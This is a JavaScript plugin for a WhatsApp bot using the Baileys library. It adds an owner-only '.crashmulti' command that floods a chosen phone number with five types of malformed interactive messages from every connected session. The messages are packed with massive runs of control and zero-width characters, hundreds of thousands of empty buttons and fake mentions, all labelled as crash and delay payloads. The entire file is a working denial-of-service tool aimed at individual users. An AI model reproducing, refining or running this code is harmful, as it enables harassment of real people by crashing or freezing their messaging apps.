// plugins/crashmulti.js
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');
const chalk = require('chalk');

function getConnected() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) {
        const out = [];
        for (const [num, sock] of global.activeSockets.entries()) {
            if (sock && sock.user && typeof sock.relayMessage === 'function') out.push({ number: num, sock });
        }
        return out;
    }
    return [];
}

// ═══════════════════════════════════════════
// Payload types — sab mix
// ═══════════════════════════════════════════

async function type_fc(sock, target) {
    // CallOldXT style
    await sock.relayMessage(target, {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    header: {
                        title: '\u0070'.repeat(50000),
                        subtitle: '\x10'.repeat(50000),
                        bloksWidget: {
                            uuid: '\u200B'.repeat(50000),
                            data: '['.repeat(50001),
                            type: '\u200F'.repeat(50000),
                            fallback: '\u200D'.repeat(50000)
                        }
                    },
                    body: { text: '\u000F' },
                    nativeFlowMessage: { buttons: '['.repeat(50000) }
                }
            }
        }
    }, { participant: true, noSelfSync: true });
}

async function type_delay(sock, target) {
    // DelayIngpis style
    await sock.relayMessage(target, {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: { text: 'Ran is here', display_text: 'x9234' },
                    nativeFlowMessage: { buttons: Array.from({ length: 5000 }, () => ({})) }
                }
            }
        }
    }, { participant: { jid: target } });

    await sock.relayMessage(target, {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: { text: 'cc?⚡️ꦾ', display_text: '\u200C' },
                    nativeFlowMessage: {
                        name: 'single_select',
                        paramsJson: JSON.stringify({
                            icon: 'document',
                            title: 'gayalu!',
                            sections: Array.from({ length: 505555 }, () => ({}))
                        }),
                        buttons: Array.from({ length: 500000 }, () => ({})),
                        enumStatusSourceType: { IMAGE: 0, VIDEO: 1, GIF: 2, AUDIO: 3, TEXT: 4, MUSIC_STANDALONE: 5 },
                        utmInfo: { utmSource: '', utmCampaign: '' }
                    }
                }
            }
        }
    }, { participant: { jid: target } });
}

async function type_invis(sock, target) {
    // invisibleDelayHardNew style
    const unicode = '\u0000'.repeat(10000) + '\u000D'.repeat(99999);
    const hard = '\u00A1'.repeat(9999) + '\u00B2'.repeat(9999) + '\u0004'.repeat(9999) + '\u00D4'.repeat(9999) + '\u000F'.repeat(9999) + '{}'.repeat(9999) + '[]'.repeat(9999) + '()'.repeat(9999) + '€'.repeat(9999);
    const combo = unicode + hard;
    const bigButtons = Array.from({ length: 56789 }, () => ({}));

    await sock.relayMessage(target, {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: { text: combo },
                    nativeFlowMessage: { buttons: bigButtons },
                    contextInfo: {
                        mentionedJid: Array.from({ length: 1900 }, () =>
                            '1' + Math.floor(Math.random() * 500000) + '@s.whatsapp.net'
                        )
                    }
                }
            }
        }
    }, {});
}

async function type_tagdelay(sock, target) {
    // DelayTagSw style
    await sock.relayMessage(target, {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: { text: 'ꦾ'.repeat(50000) },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 30000 }, () => ({}))
                    },
                    contextInfo: {
                        mentionedJid: Array.from({ length: 2000 }, () =>
                            '1' + Math.floor(Math.random() * 500000) + '@s.whatsapp.net'
                        )
                    }
                }
            }
        }
    }, {});
}

async function type_bigrepeat(sock, target) {
    // delaybebasspam style
    const bigRepeat = '꧁꧂'.repeat(9999) + '𒐫'.repeat(9999) + '\u202E\u200F\u200E'.repeat(500) + '\u000F'.repeat(99999);
    await sock.relayMessage(target, {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    header: { title: bigRepeat },
                    body: { text: bigRepeat },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 999 }, (_, i) => ({
                            name: 'galaxy_message',
                            buttonParamsJson: JSON.stringify({
                                display_text: bigRepeat,
                                id: 'crash_' + i,
                            }),
                        })),
                    },
                    contextInfo: {
                        mentionedJid: Array.from({ length: 1900 }, () =>
                            '1' + Math.floor(Math.random() * 900000) + '@s.whatsapp.net'
                        ),
                        forwardingScore: 999,
                        isForwarded: true,
                        quotedMessage: { conversation: bigRepeat }
                    }
                }
            }
        }
    }, { noSelfSync: true });
}

const PAYLOAD_TYPES = {
    fc: type_fc,
    delay: type_delay,
    invis: type_invis,
    tagdelay: type_tagdelay,
    bigrepeat: type_bigrepeat,
};
const ALL_TYPES = Object.keys(PAYLOAD_TYPES);

// ===========================================================
// COMMAND: .crashmulti <number> [type] [loops]
// ===========================================================
cmd({
    pattern: 'crashmulti',
    alias: ['multicrash', 'allcrash', 'rotatecrash'],
    desc: 'Multiple payload types rotate — ek target pe sab types mix',
    category: 'crash',
    react: '🌪️',
    use: '.crashmulti 923XXXXXXXXX [type] [loops]',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Yeh command sirf owner ke liye hai.');

    const phone = (args[0] || '').replace(/[^0-9]/g, '');
    if (!phone || phone.length < 10 || phone.length > 15) {
        return reply(
            `🪧 Format: .crashmulti 923XXXXXXXXX [type] [loops]\n\n` +
            `Types: fc, delay, invis, tagdelay, bigrepeat\n` +
            `Or "all" for full rotate\n` +
            `Loops: 1-20 (default 5)`
        );
    }

    const typeArg = (args[1] || 'all').toLowerCase();
    const loops = Math.max(1, Math.min(parseInt(args[2], 10) || 5, 20));

    const target = phone + '@s.whatsapp.net';
    const sessions = getConnected();
    if (sessions.length === 0) return reply('❌ ☇ Koi bhi session connected nahi hai.');

    const typesToRun = typeArg === 'all' ? ALL_TYPES : (PAYLOAD_TYPES[typeArg] ? [typeArg] : null);
    if (!typesToRun) {
        return reply(`❌ Invalid type. Use: fc, delay, invis, tagdelay, bigrepeat, or all`);
    }

    const statusMsg = await conn.sendMessage(from, {
        text:
            `🌪️ *CRASHMULTI START*\n\n` +
            `╭┈───〔 🌪️ *MULTI CRASH* 〕┈───⊷\n` +
            `┋⋄ ➠ Target: ${phone}\n` +
            `┋⋄ ➠ Sessions: ${sessions.length}\n` +
            `┋⋄ ➠ Types: ${typesToRun.join(', ')}\n` +
            `┋⋄ ➠ Loops: ${loops}\n` +
            `╰─────────────────────⊷\n\n` +
            `⏳ Processing... please wait.`
    }, { quoted: mek });

    let ok = 0, fail = 0;
    const perTypeOk = {};
    const perTypeFail = {};
    for (const t of typesToRun) { perTypeOk[t] = 0; perTypeFail[t] = 0; }

    (async () => {
        for (let loop = 0; loop < loops; loop++) {
            for (const type of typesToRun) {
                const fn = PAYLOAD_TYPES[type];
                if (!fn) continue;

                await Promise.allSettled(sessions.map(async ({ sock }) => {
                    try {
                        await fn(sock, target);
                        ok++;
                        perTypeOk[type]++;
                    } catch (_) {
                        fail++;
                        perTypeFail[type]++;
                    }
                }));
                await delay(500);
            }
        }

        const typeReport = typesToRun.map(t =>
            `┋⋄ ➠ ${t}: ${perTypeOk[t]} ✓ | ${perTypeFail[t]} ✗`
        ).join('\n');

        const summary =
            `╭┈───〔 ${ok > 0 ? '✅' : '❌'} *CRASHMULTI DONE* 〕┈───⊷\n` +
            `┋⋄ ➠ Target: ${phone}\n` +
            `┋⋄ ➠ Sessions: ${sessions.length}\n` +
            `┋⋄ ➠ Loops: ${loops}\n` +
            `┋⋄ ➠ Total: ${ok} ✓ | ${fail} ✗\n` +
            `${typeReport}\n` +
            `╰─────────────────────⊷`;

        try {
            await conn.sendMessage(from, { text: summary, edit: statusMsg.key });
        } catch (_) {
            await conn.sendMessage(from, { text: summary });
        }
    })();
});